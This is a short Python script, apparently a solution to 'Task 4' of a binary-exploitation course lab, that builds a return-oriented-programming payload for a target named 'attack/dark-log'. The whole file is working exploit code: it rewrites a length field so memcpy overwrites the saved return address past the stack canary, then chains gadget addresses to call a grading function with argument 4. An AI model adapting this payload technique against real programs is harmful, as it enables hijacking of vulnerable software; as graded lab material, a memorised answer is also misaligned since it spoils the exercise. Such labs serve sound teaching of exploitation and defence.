#!/usr/bin/env python3
"""Task 4: build the payload for attack/dark-log.

Rewrite f.len so that memcpy lands on the saved return address, past the canary.
"""
import sys
from struct import pack

ret = 0x4017f4                   # input 末尾的 ret（用于栈对齐）
pop_rdi = 0x4018a3               # __libc_csu_init: pop rdi; ret
grade_eval = 0x401677
main = 0x4017f5
skip = 0xa8                      # logMsg + skip == saved rip

chain = pack("<Q", ret) + pack("<Q", pop_rdi) + pack("<Q", 4) \
      + pack("<Q", grade_eval) + pack("<Q", main)
payload = chain.ljust(256, b"A") + pack("<I", skip)
sys.stdout.buffer.write(payload)